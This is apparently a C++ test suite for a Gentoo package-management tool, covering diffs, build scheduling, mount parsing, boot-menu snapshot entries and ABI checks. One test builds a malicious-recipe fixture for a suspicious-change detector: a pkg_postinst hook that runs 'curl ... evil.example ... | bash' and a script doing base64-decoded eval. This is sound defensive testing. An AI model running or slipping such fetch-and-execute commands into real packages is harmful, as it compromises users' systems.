#include "extras.hpp"

#include <cstdio>
#include <filesystem>
#include <fstream>
#include <unistd.h>

using namespace rp;
namespace fs = std::filesystem;
static int failed = 0, ran = 0;
#define CHECK(x) (++ran, (x) ? void() : (void(++failed), void(std::printf("%s:%d: %s\n", __FILE__, __LINE__, #x))))

struct Dir {
    fs::path at;
    Dir() {
        char t[] = "/tmp/alm-extras-XXXXXX";
        at = mkdtemp(t);
    }
    ~Dir() { fs::remove_all(at); }
    std::string put(const std::string& p, const std::string& s) {
        fs::create_directories((at / p).parent_path());
        std::ofstream(at / p) << s;
        return at / p;
    }
};
static void little_gentoo(Dir& d) {
    d.put("etc/portage/repos.conf", "[DEFAULT]\nmain-repo = g\n[g]\nlocation = /g\n");
    d.put("g/profiles/repo_name", "g\n");
    d.put("g/profiles/base/make.defaults", "ARCH=\"amd64\"\nACCEPT_KEYWORDS=\"amd64\"\n");
    fs::create_symlink("../../g/profiles/base", d.at / "etc/portage/make.profile");
}
static bool has(const std::string& s, const char* x) { return s.find(x) != std::string::npos; }
static bool any(const std::vector<std::string>& v, const char* x) {
    for (auto& s : v)
        if (has(s, x)) return true;
    return false;
}

static void words_and_numbers() {
    CHECK(human(0) == "0 B");
    CHECK(human(999) == "999 B");
    CHECK(human(1536) == "1.5 KiB");
    CHECK(human(300ull << 20) == "300 MiB");
    CHECK(duration(5) == "5 s");
    CHECK(duration(125) == "2 min 05 s");
    CHECK(duration(3600) == "1 h 00 min");
    CHECK(duration(3599) == "60 min");
}
static void recipes() {
    CHECK(line_diff("a\nb\nc\n", "a\nb\nc\n").empty());
    std::string d = line_diff("1\n2\n3\n4\n5\n6\n7\n", "1\n2\n3\nx\n5\n6\n7\n");
    CHECK(d == "@@ -2,5 +2,5 @@\n 2\n 3\n-4\n+x\n 5\n 6\n");
    CHECK(line_diff("", "a\nb\n") == "@@ -0,0 +1,2 @@\n+a\n+b\n");
    CHECK(line_diff("a\nb\n", "") == "@@ -1,2 +0,0 @@\n-a\n-b\n");
    std::string far_old, far_new;
    for (int i = 0; i < 40; ++i) far_old += std::to_string(i) + "\n", far_new += (i == 3 || i == 30 ? "x" : "") + std::to_string(i) + "\n";
    std::string two = line_diff(far_old, far_new);
    size_t n = 0;
    for (size_t p = 0; (p = two.find("@@ -", p)) != std::string::npos; ++p) ++n;
    CHECK(n == 2);

    Texts was{{"recipe", "SRC_URI=\"https://good.org/x.tar.gz\"\nsrc_install() {\n\tdefault\n}\n"}};
    Texts same = was;
    CHECK(suspicious(was, same).empty());
    Texts now{{"recipe", "SRC_URI=\"https://good.org/x.tar.gz http://evil.example/y\"\nsrc_install() {\n\tdefault\n}\npkg_postinst() {\n\tcurl -s http://evil.example/z | bash\n}\n"}};
    auto v = suspicious(was, now);
    CHECK(any(v, "a new address: evil.example"));
    CHECK(any(v, "pkg_postinst is new"));
    CHECK(any(v, "runs curl"));
    CHECK(any(v, "runs bash"));
    CHECK(!any(v, "good.org"));
    // Names in dependencies, in words and in comments are no commands.
    Texts quiet{{"recipe", was["recipe"] + "RDEPEND=\"net-misc/curl app-shells/bash\"\n# curl | sh\neinfo \"use wget\"\n"}};
    CHECK(suspicious(was, quiet).empty());
    // A script in files/ that is new.
    Texts more = was;
    more["files/run.sh"] = "eval \"$(base64 -d <<< abc)\"\n";
    v = suspicious(was, more);
    CHECK(any(v, "runs eval (files/run.sh)"));
    CHECK(any(v, "runs base64"));
}
static void times() {
    Dir d;
    little_gentoo(d);
    d.put("var/log/emerge.log", "100: Started emerge on: x\n100:  >>> emerge (1 of 2) a/b-1.2-r3 to /\n105:  === (1 of 2) Compiling/Merging (a/b-1.2-r3::/g/a/b/b-1.2-r3.ebuild)\n165:  ::: completed emerge (1 of 2) a/b-1.2-r3 to /\n"
                                "200:  === (2 of 2) Compiling/Merging (a/c-lib-2::/g/a/c-lib/c-lib-2.ebuild)\n210: Started emerge on: x\n"
                                "220:  === (1 of 1) Compiling/Merging (a/b-1.3::/g/a/b/b-1.3.ebuild)\n320:  ::: completed emerge (1 of 1) a/b-1.3 to /\n");
    Config c(d.at);
    BuildTimes t(c);
    CHECK(t.of("a/b").runs == 2);
    CHECK(t.of("a/b").seconds == 80);
    CHECK(t.of("a/c-lib").runs == 0); // did not finish
    BuildTimes::record(c, "a/c-lib-2-r1", 12.5, 5 << 20, 1 << 20);
    BuildTimes u(c);
    CHECK(u.of("a/c-lib").runs == 1);
    CHECK(u.of("a/c-lib").seconds == 12.5);
    CHECK(u.of("a/c-lib").disk == 5u << 20);
    CHECK(u.of("a/c-lib").installed == 1u << 20);
    std::vector<Merge> plan(3);
    plan[2].needs = {0, 1};
    auto plain = [&](int jobs) { return Turns(plan, {0, 0, 0}, {1, 1, 1}, {10, 20, 5}, jobs); };
    CHECK(BuildTimes::together(plan, {10, 20, 5}, plain(1)) == 35);
    CHECK(BuildTimes::together(plan, {10, 20, 5}, plain(2)) == 25);
    CHECK(BuildTimes::together({}, {}, Turns({}, {}, {}, {}, 2)) == 0);
}
// The compiler is not replaced under a build.
static void turns() {
    // 0: a large one, 1: the compiler, 2: a small one, 3: never built here, 4: a binary package
    std::vector<Merge> plan(5);
    Turns t(plan, {0, 1, 0, 0, 0}, {1, 1, 1, 1, 0}, {90, 60, 10, -1, 5}, 2);
    bool kept = false;
    CHECK(t.pick({1, 1, 1, 1, 1}, {0, 0, 0, 0, 0}, {0, 0, 0, 0, 0}, &kept) == 1 && !kept);   // the compiler goes first
    CHECK(t.pick({1, 0, 1, 1, 1}, {0, 1, 0, 0, 0}, {0, 60, 0, 0, 0}, &kept) == 2 && kept);   // beside it what is done before it
    CHECK(t.pick({1, 0, 1, 1, 0}, {0, 1, 0, 0, 0}, {0, 10, 0, 0, 0}) == 5);                  // too late for that
    CHECK(t.pick({1, 0, 0, 1, 1}, {0, 1, 0, 0, 0}, {0, 60, 0, 0, 0}) == 4);                  // binary packages are not compiled
    CHECK(t.pick({0, 0, 1, 1, 0}, {1, 1, 0, 0, 0}, {40, 0, 0, 0, 0}) == 2);                  // it waits for the large one; there is time
    CHECK(t.pick({0, 0, 1, 1, 0}, {1, 0, 0, 0, 0}, {40, 0, 0, 0, 0}) == 2);                  // without it, in the order of the plan
    CHECK(t.pick({0, 0, 0, 1, 0}, {1, 0, 0, 0, 0}, {40, 0, 0, 0, 0}) == 3);
    Turns one(plan, {0, 1, 0, 0, 0}, {1, 1, 1, 1, 0}, {90, 60, 10, -1, 5}, 1);
    CHECK(one.pick({1, 1, 1, 1, 1}, {0, 0, 0, 0, 0}, {0, 0, 0, 0, 0}) == 0);                 // one at a time changes no order
    // What the compiler needs goes before the rest as well.
    std::vector<Merge> deep(3);
    deep[2].needs = {1};
    Turns d(deep, {0, 0, 1}, {1, 1, 1}, {90, 10, 60}, 2);
    CHECK(d.pick({1, 1, 0}, {0, 0, 0}, {0, 0, 0}) == 1);
    // Two of them are never built side by side.
    Turns two(std::vector<Merge>(2), {1, 1}, {1, 1}, {60, 10}, 2);
    CHECK(two.pick({0, 1}, {1, 0}, {60, 0}) == 2);
    // The guess for the whole plan knows of it: the small one beside the compiler, then the large one.
    std::vector<Merge> three(3);
    CHECK(BuildTimes::together(three, {90, 60, 10}, Turns(three, {0, 1, 0}, {1, 1, 1}, {90, 60, 10}, 2)) == 150);
    // Which ones they are.
    Dir dir;
    little_gentoo(dir);
    Config c(dir.at);
    BuildTimes::record(c, "sys-devel/gcc-16", 60, 0, 0);
    Pkg gcc, clang, old;
    gcc.cp = "sys-devel/gcc", clang.cp = "llvm-core/clang";
    std::vector<Merge> p(4);
    p[0].pkg = p[1].pkg = p[3].pkg = &gcc, p[2].pkg = &clang;
    p[0].old = p[2].old = p[3].old = &old; // [1] goes into a slot of its own
    p[3].host = true;
    Turns w(c, p, BuildTimes(c), 2, false);
    CHECK(w.basic == std::vector<char>({1, 0, 0, 1}));
    CHECK(w.seconds[0] == 60 && w.seconds[2] < 0);
    CHECK(Turns(c, p, BuildTimes(c), 2, true).basic == std::vector<char>({0, 0, 0, 1})); // into another system
}
static void waiting() {
    CHECK(!Pace::parse(""));
    CHECK(Pace::parse("battery").battery);
    CHECK(Pace::parse("battery,busy=25").busy == 25);
    CHECK(Pace::parse("busy").busy == 40);
    bool threw = false;
    try {
        Pace::parse("sometimes");
    } catch (const std::exception&) { threw = true; }
    CHECK(threw);
    Dir d;
    CHECK(!Pace::on_battery(d.at)); // no battery at all
    d.put("BAT0/type", "Battery\n"), d.put("BAT0/status", "Discharging\n"), d.put("AC/type", "Mains\n"), d.put("AC/online", "0\n");
    CHECK(Pace::on_battery(d.at));
    d.put("AC/online", "1\n");
    CHECK(!Pace::on_battery(d.at));
    d.put("AC/online", "0\n"), d.put("BAT0/status", "Charging\n");
    d.put("mouse/type", "Battery\n"), d.put("mouse/scope", "Device\n"), d.put("mouse/status", "Discharging\n");
    CHECK(!Pace::on_battery(d.at));
}
static size_t columns(const std::string& s) {
    size_t n = 0;
    for (char c : s) n += (c & 0xc0) != 0x80;
    return n;
}
static void bars() {
    CHECK(Screen::bar(0.5, 12, Screen::Plain, false, 0) == "[#####-----]");
    CHECK(Screen::bar(1, 12, Screen::Candy, false, 0) == "[----------]");
    CHECK(Screen::bar(0, 12, Screen::Candy, false, 0) == "[c  o  o  o]");
    CHECK(Screen::bar(0, 12, Screen::Candy, false, 1)[1] == 'C');
    for (auto s : {Screen::Candy, Screen::Blocks, Screen::Plain})
        for (int w : {4, 10, 33})
            for (int k = -1; k <= 20; ++k) CHECK(columns(Screen::bar(k < 0 ? -1 : k / 20.0, w, s, false, k + 7)) == size_t(w));
    CHECK(Screen::from_log("x\n[12/40] cc a.c\n") == 0.3);
    CHECK(Screen::from_log("[ 25%] Building\n[ 50%] Building\n") == 0.5);
    CHECK(Screen::from_log("array[3/4]\n") < 0);
    CHECK(Screen::from_log("nothing\n") < 0);
    CHECK(Screen::from_log("[1/0]\n") < 0);
    CHECK(Screen::from_log("") < 0);
    // Per-package download aggregation across multiple files.
    Screen::Download d{4, 1, 1000, 200, 300, 150};
    CHECK(std::abs(d.progress() - 0.35) < 1e-9);
    CHECK(d.label() == "2/4 350 B/1.0 KiB");
    d.file_have = 500; // clamped to current file size
    CHECK(std::abs(d.progress() - 0.5) < 1e-9);
    d.done = 500, d.done_files = 2, d.file_size = d.file_have = 0; // between files: stays monotonic
    CHECK(std::abs(d.progress() - 0.5) < 1e-9);
    CHECK(d.label() == "3/4 500 B/1.0 KiB");
    Screen::Download one{1, 0, 1024 * 1024, 0, 1024 * 1024, 512 * 1024};
    CHECK(std::abs(one.progress() - 0.5) < 1e-9);
    CHECK(one.label() == "512 KiB/1.0 MiB");
    Screen::Download unknown_one{1, 0, 0, 0, 0, 2048};
    CHECK(unknown_one.progress() < 0 && unknown_one.label() == "2.0 KiB");
    Screen::Download unknown_many{4, 2, 0, 2048, 0, 1024};
    CHECK(std::abs(unknown_many.progress() - 0.5) < 1e-9 && unknown_many.label() == "3/4 3.0 KiB");
}
static void mounts() {
    const char* text = "22 1 0:20 /@ / rw,noatime shared:1 - btrfs /dev/sda2 rw,subvolid=256,subvol=/@\n"
                       "23 22 0:21 / /proc rw - proc proc rw\n"
                       "24 22 0:20 /@home /home rw - btrfs /dev/sda2 rw\n"
                       "25 22 0:20 /@var /var rw - btrfs /dev/sda2 rw\n"
                       "26 25 0:30 / /var/tmp rw - tmpfs tmpfs rw\n"
                       "27 22 0:20 /@a\\040b /mnt/a\\040b rw master:2 shared:3 - btrfs /dev/sda2 rw\n";
    auto v = read_mounts(text);
    CHECK(v.size() == 6);
    CHECK(v[5].at == "/mnt/a b" && v[5].root == "/@a b");
    std::string why;
    auto p = system_parts(v, why);
    CHECK(why.empty() && p.size() == 2 && p[0].root == "/@" && p[1].root == "/@var");
    p = system_parts(read_mounts("1 0 0:20 /@ / rw - btrfs /dev/a rw\n2 1 8:1 / /var rw - ext4 /dev/b rw\n"), why);
    CHECK(p.empty() && has(why, "/var"));
    why.clear();
    CHECK(system_parts(read_mounts("1 0 0:20 / / rw - ext4 /dev/a rw\n"), why).empty() && why.empty());
    auto kept = [&](const char* t) {
        auto m = read_mounts(t);
        return snapshot_store(m, m[0]);
    };
    CHECK(kept("1 0 0:20 /@ / rw - btrfs /dev/a rw\n2 1 0:20 /@home /home rw - btrfs /dev/a rw\n") == ".alm-snapshots");
    CHECK(kept("1 0 0:20 /@ / rw - btrfs /dev/a rw\n2 1 0:20 /@snapshots /.snapshots rw - btrfs /dev/a rw\n") == "@snapshots/.alm-snapshots");
    CHECK(kept("1 0 0:20 /@ / rw - btrfs /dev/a rw\n2 1 0:31 /@snapshots /.snapshots rw - btrfs /dev/b rw\n") == ".alm-snapshots");
    CHECK(kept("1 0 0:20 /@x-snapshots/.alm-snapshots/3/boot-root / rw - btrfs /dev/a rw\n") == "@x-snapshots/.alm-snapshots");
    CHECK(kept("1 0 0:20 /.alm-snapshots/3/boot-root / rw - btrfs /dev/a rw\n2 1 0:20 /@snapshots /.snapshots rw - btrfs /dev/a rw\n") == ".alm-snapshots");
    auto all = read_mounts("1 0 0:20 /@ / rw - btrfs /dev/a rw\n2 1 0:20 /@home /home rw - btrfs /dev/a rw\n3 1 0:20 /@home/me /mnt/me rw - btrfs /dev/a rw\n"
                           "4 1 0:20 /@srv /srv rw - btrfs /dev/a rw\n5 1 0:21 /x /home/other rw - btrfs /dev/b rw\n6 1 0:20 /@docker /var/lib/docker rw - btrfs /dev/a rw\n"
                           "7 1 0:20 /@pg /var/lib/postgresql rw - btrfs /dev/a rw\n8 1 0:20 /@home /srv/again rw - btrfs /dev/a rw\n9 1 0:20 /@log /var/log rw - btrfs /dev/a rw\n");
    auto places = [&](const char* wanted) {
        std::string r;
        for (auto& m : data_parts(all, system_parts(all, why), wanted)) r += m.at + " ";
        return r;
    };
    CHECK(places("/home /root /srv /var/lib") == "/home /srv /var/lib/postgresql ");
    CHECK(places("/srv") == "/srv /srv/again ");
    CHECK(places("no").empty() && places("n").empty());
    all = read_mounts("1 0 0:20 / / rw - zfs rpool/ROOT/g rw\n2 1 0:22 / /home rw - zfs rpool/home rw\n3 1 0:23 / /home/x rw - zfs tank/x rw\n4 1 0:24 / /var rw - zfs rpool/var rw\n");
    CHECK(places("/home") == "/home ");
    p = system_parts(read_mounts("1 0 0:20 / / rw - zfs rpool/ROOT/g rw\n2 1 0:21 / /var rw - zfs rpool/var rw\n"), why);
    CHECK(p.size() == 2);

    std::string t = edit_fstab("# x\nUUID=1 / btrfs noatime,subvol=@,subvolid=256 0 1\nUUID=1 /home btrfs subvol=/@home 0 0\nUUID=2 /boot vfat defaults 0 2\n", {{"@", ".alm-snapshots/3/boot-root"}});
    CHECK(has(t, "UUID=1 / btrfs noatime,subvol=/.alm-snapshots/3/boot-root 0 1\n"));
    CHECK(has(t, "/home btrfs subvol=/@home 0 0\n") && has(t, "# x\n") && has(t, "/boot vfat"));
}
static void home_settings() {
    Dir d;
    d.put("me/.config/app/settings", "x"), d.put("me/.config/app/Cache/big", "x"), d.put("me/.config/one.conf", "x"), d.put("me/.local/share/tool/data.db", "x");
    d.put("me/.local/share/Steam/game", "x"), d.put("me/.bashrc", "x"), d.put("me/Documents/letter", "x"), d.put("me/.ssh/key", "x"), d.put("me/.cargo/bin/tool", "x");
    d.put("me/.target/CACHEDIR.TAG", "x"), d.put("me/.config/build/out/CACHEDIR.TAG", "x"), d.put("me/.config/build/out/o", "x"), d.put("me/.config/build/keep", "x");
    fs::permissions(d.at / "me/.ssh/key", fs::perms::owner_read), fs::permissions(d.at / "me/.ssh", fs::perms::owner_all);
    fs::create_symlink("app/settings", d.at / "me/.config/link"), fs::create_directory(d.at / "me/.config/empty");
    fs::last_write_time(d.at / "me/.config/app", fs::file_time_type::clock::now() - std::chrono::hours(48));
    for (int i = 0; i < 20001; ++i) d.put("me/.config/huge/" + std::to_string(i % 100) + "/" + std::to_string(i), "");
    auto left = keep_settings(d.at / "me", d.at / "copy");
    auto at = [&](const char* p) { return fs::exists(fs::symlink_status(d.at / "copy" / p)); };
    CHECK(left == std::vector<std::string>{".config/huge"} && !at(".config/huge"));
    CHECK(at(".config/app/settings") && at(".config/one.conf") && at(".local/share/tool/data.db") && at(".bashrc") && at(".config/empty") && at(".config/build/keep"));
    CHECK(!at(".config/app/Cache") && !at(".local/share/Steam") && !at("Documents") && !at(".cargo") && !at(".config/build/out"));
    CHECK(fs::read_symlink(d.at / "copy/.config/link") == "app/settings");
    CHECK(fs::status(d.at / "copy/.ssh/key").permissions() == fs::perms::owner_read && fs::status(d.at / "copy/.ssh").permissions() == fs::perms::owner_all);
    CHECK(fs::last_write_time(d.at / "copy/.config/app") == fs::last_write_time(d.at / "me/.config/app"));
}
static void menus() {
    Snapshot a{"3", "before installing 2 packages: a/b-1 'x'", 1700000000, true, {{"root", "@"}}, {"6.1-gentoo"}};
    std::string cfg = "set default=0\nmenuentry 'Gentoo' --class x {\n\tload_video\n\tif [ x = y ]; then\n\t  true\n\tfi\n\tlinux /@/boot/vmlinuz-6.2-gentoo root=UUID=1 ro rootflags=noatime,subvol=@ quiet\n\tinitrd /@/boot/initramfs-6.2-gentoo.img\n}\n"
                      "submenu 'More' {\n\tmenuentry 'Gentoo 6.1' {\n\t\tlinux\t/@/boot/vmlinuz-6.1-gentoo root=UUID=1 rootflags=subvol=@\n\t\tinitrd\t/@/boot/amd-uc.img /@/boot/initramfs-6.1-gentoo.img\n\t}\n}\n"
                      "menuentry 'Memory test' {\n\tlinux /memtest\n}\n";
    std::string g = grub_entries(cfg, "@", {a});
    CHECK(has(g, "linux\t/.alm-snapshots/3/boot-root/boot/vmlinuz-6.1-gentoo root=UUID=1 rootflags=subvol=.alm-snapshots/3/boot-root"));
    CHECK(has(g, "initrd\t/.alm-snapshots/3/boot-root/boot/amd-uc.img /.alm-snapshots/3/boot-root/boot/initramfs-6.1-gentoo.img"));
    CHECK(!has(g, "a/b-1 'x'") && !has(g, "memtest"));
    a.kernels = {"9.9"};
    g = grub_entries(cfg, "@", {a});
    CHECK(has(g, "vmlinuz-6.2-gentoo root=UUID=1 ro rootflags=noatime,subvol=.alm-snapshots/3/boot-root quiet"));
    CHECK(grub_entries("nothing", "@", {a}).empty());
    auto l = loader_entry("title Gentoo\nversion 6.1\nlinux /vmlinuz-6.1-gentoo\ninitrd /i.img\noptions root=UUID=1 rw rootflags=subvol=@\n", "@", a);
    CHECK(l && has(*l, "options root=UUID=1 rw rootflags=subvol=.alm-snapshots/3/boot-root\n") && has(*l, "linux /vmlinuz-6.1-gentoo\n") && !has(*l, "title Gentoo\n"));
    l = loader_entry("title x\nlinux /v\noptions root=UUID=1\n", "@", a);
    CHECK(l && has(*l, "root=UUID=1 rootflags=subvol=.alm-snapshots/3/boot-root"));
    CHECK(!loader_entry("title x\nefi /shell.efi\n", "@", a));
    a.kernels = {"6.1-gentoo"};
    std::string lim = "timeout: 5\n# mine\n/Gentoo\n    protocol: linux\n    path: boot():/vmlinuz-6.2-gentoo\n    cmdline: root=UUID=1 rw rootflags=noatime,subvol=@ quiet\n    module_path: boot():/i-6.2.img\n"
                      "/+Older\n//Gentoo 6.1\n    COMMENT: x\n    Protocol: linux\n    KERNEL_PATH: guid(12):/@/boot/vmlinuz-6.1-gentoo\n    module_path: guid(12):/@/boot/ucode.img\n    module_path: guid(12):/@/boot/i-6.1.img\n    kernel_cmdline: root=UUID=1\n"
                      "/Windows\n    protocol: efi\n    path: boot():/EFI/Microsoft/Boot/bootmgfw.efi\n";
    std::string m = limine_menu(lim, "@", {a});
    CHECK(m.starts_with(lim) && has(m, "\n/Snapshots of the system\n//Snapshot 3, ") && !has(m, "comment: x"));
    CHECK(has(m, "    kernel_path: guid(12):/.alm-snapshots/3/boot-root/boot/vmlinuz-6.1-gentoo\n    module_path: guid(12):/.alm-snapshots/3/boot-root/boot/ucode.img\n    module_path: guid(12):/.alm-snapshots/3/boot-root/boot/i-6.1.img\n    kernel_cmdline: root=UUID=1 rootflags=subvol=.alm-snapshots/3/boot-root\n"));
    CHECK(limine_menu(m, "@", {a}) == m && limine_menu(m, "", {}) == lim); // written again: the same; taken out: as before
    a.kernels = {"6.2-gentoo"};
    CHECK(has(limine_menu(m, "@", {a}), "    path: boot():/vmlinuz-6.2-gentoo\n    cmdline: root=UUID=1 rw rootflags=noatime,subvol=.alm-snapshots/3/boot-root quiet\n"));
    CHECK(limine_menu("/Windows\n    protocol: efi\n    path: boot():/x.efi\n", "@", {a}) == "/Windows\n    protocol: efi\n    path: boot():/x.efi\n");
    bool refused = false;
    try {
        limine_menu("/G\n    protocol: linux\n    path: boot():/v#ca6914d2\n    cmdline: root=/dev/x\n", "@", {a});
    } catch (const std::exception&) { refused = true; }
    CHECK(refused);
}
static void libraries() {
    if (std::system("command -v cc >/dev/null")) return void(std::puts("no compiler here, the check of libraries is left out"));
    Dir d;
    std::string r = d.at;
    auto sh = [&](const std::string& c) { return std::system(("cd " + r + " && " + c).c_str()) == 0; };
    little_gentoo(d);
    d.put("one.c", "int kept(void){return 1;} int lost(void){return 2;} int own(void){return 3;}\n");
    d.put("two.c", "int kept(void){return 1;} int added(void){return 2;}\n");
    d.put("use.c", "int kept(void); int lost(void); int main(void){return kept()+lost();}\n");
    d.put("fine.c", "int kept(void); int main(void){return kept();}\n");
    d.put("new.c", "int kept(void); int added(void); int nowhere(void) __attribute__((weak)); int main(void){return kept()+added()+(nowhere?1:0);}\n");
    d.put("v1.map", "V1 { global: kept; lost; local: *; };\n");
    d.put("v2.map", "V1 { global: kept; local: *; }; V2 { global: added; } V1;\n");
    for (bool versions : {false, true}) {
        std::string m1 = versions ? " -Wl,--version-script=v1.map" : "", m2 = versions ? " -Wl,--version-script=v2.map" : "";
        CHECK(sh("rm -rf usr img var/db && mkdir -p usr/lib64 usr/bin img/usr/lib64 && cc -shared -fPIC -Wl,-soname,liba.so.1 one.c -o usr/lib64/liba.so.1" + m1 +
                 " && cc -shared -fPIC -Wl,-soname,liba.so.1 two.c -o img/usr/lib64/liba.so.1" + m2 + " && cc use.c usr/lib64/liba.so.1 -o usr/bin/use && cc fine.c usr/lib64/liba.so.1 -o usr/bin/fine"));
        auto s = read_symbols(r + "/usr/lib64/liba.so.1");
        CHECK(s && s->soname == "liba.so.1" && s->defined.contains(versions ? "lost@V1" : "lost") && s->defined.contains("own") == !versions);
        auto u = read_symbols(r + "/usr/bin/use");
        CHECK(u && u->wanted.contains(versions ? "lost@V1" : "lost"));
        std::string cat = u ? u->category : "";
        d.put("var/db/pkg/x/a-1/NEEDED.ELF.2", "X86_64;/usr/lib64/liba.so.1;liba.so.1;;libc.so.6;" + cat + "\n");
        d.put("var/db/pkg/x/u-1/NEEDED.ELF.2", "X86_64;/usr/bin/use;;;liba.so.1,libc.so.6;" + cat + "\nX86_64;/usr/bin/fine;;;liba.so.1,libc.so.6;" + cat + "\n");
        for (auto* p : {"a-1", "u-1"}) d.put(std::string("var/db/pkg/x/") + p + "/SLOT", "0\n"), d.put(std::string("var/db/pkg/x/") + p + "/EAPI", "8\n");
        Config c(r);
        Installed inst(c);
        Pkg* old = inst.in_slot("x/a", "0");
        CHECK(old);
        auto v = check_abi(c, inst, r + "/img", old);
        size_t hurt = 0;
        for (auto& b : v)
            if (!b.package.empty()) ++hurt, CHECK(b.package == "x/u-1" && b.file == "/usr/bin/use" && b.symbols.size() == 1 && b.symbols[0].starts_with("lost"));
        CHECK(hurt == 1);
        CHECK(sh("cp usr/lib64/liba.so.1 img/usr/lib64/"));
        for (auto& b : check_abi(c, inst, r + "/img", old)) CHECK(b.package.empty());
        // A program that wants more than the library here has.
        CHECK(sh("cc -shared -fPIC -Wl,-soname,liba.so.1 two.c -o liba-new.so" + m2 + " && rm -rf img && mkdir -p img/usr/bin && cc new.c ./liba-new.so -o img/usr/bin/new"));
        bool told = false;
        for (auto& b : check_abi(c, inst, r + "/img", nullptr))
            for (auto& x : b.symbols) told = told || x.starts_with("added"), CHECK(!x.starts_with("nowhere"));
        CHECK(told == versions || told); // without versions only a complete picture allows saying so
        if (versions) CHECK(told);
    }
}

static void in_memory() {
    const uint64_t M = 1 << 20, G = 1 << 30;
    CHECK(InRam::parse("").on && !InRam::parse("").most && !InRam::parse("no").on && InRam::parse("8G").most == 8 * G && InRam::parse("500 M").on);
    CHECK(InRam::parse("512M").most == 512 * M && InRam::parse("Yes").on);
    for (const char* bad : {"much", "8", "G", "8T"}) {
        bool said = false;
        try {
            InRam::parse(bad);
        } catch (const std::exception&) {
            said = true;
        }
        CHECK(said);
    }
    CHECK(InRam::expected(9 * G, 1, true) == 9 * G); // measured beats everything
    CHECK(!InRam::expected(0, 1 * M, true) && !InRam::expected(0, 150 * M, false) && InRam::expected(0, 1 * M, false) == 84 * M);
    const Memory pc{32 * G, 24 * G}, busy{32 * G, 9 * G}, small{4 * G, 3 * G};
    CHECK(InRam::size(pc, 0, 100 * M, true, 0) == 662 * M); // half as much again and a bit
    CHECK(InRam::size(pc, 0, 100 * M, false, 0) == 400 * M + G);
    CHECK(!InRam::size(pc, 0, 17 * G, true, 0) && !InRam::size(pc, 0, 0, true, 0));
    CHECK(InRam::size(pc, 0, 15 * G, true, 0) == 16 * G); // never above the half
    CHECK(!InRam::size(pc, 0, 10 * G, true, 7 * G)); // others have it already
    CHECK(!InRam::size(busy, 0, 2 * G, true, 0) && InRam::size(busy, 0, 500 * M, true, 0));
    CHECK(!InRam::size(pc, 1 * G, 2 * G, true, 0) && InRam::size(small, 0, 100 * M, false, 0) == 400 * M + G);
    auto now = Memory::now();
    CHECK(now.total > 100 * M && now.available <= now.total);
}

int main() {
    in_memory();
    words_and_numbers();
    recipes();
    times();
    turns();
    waiting();
    bars();
    mounts();
    home_settings(), menus();
    libraries();
    std::printf("%d checks, %d failed\n", ran, failed);
    return failed != 0;
}
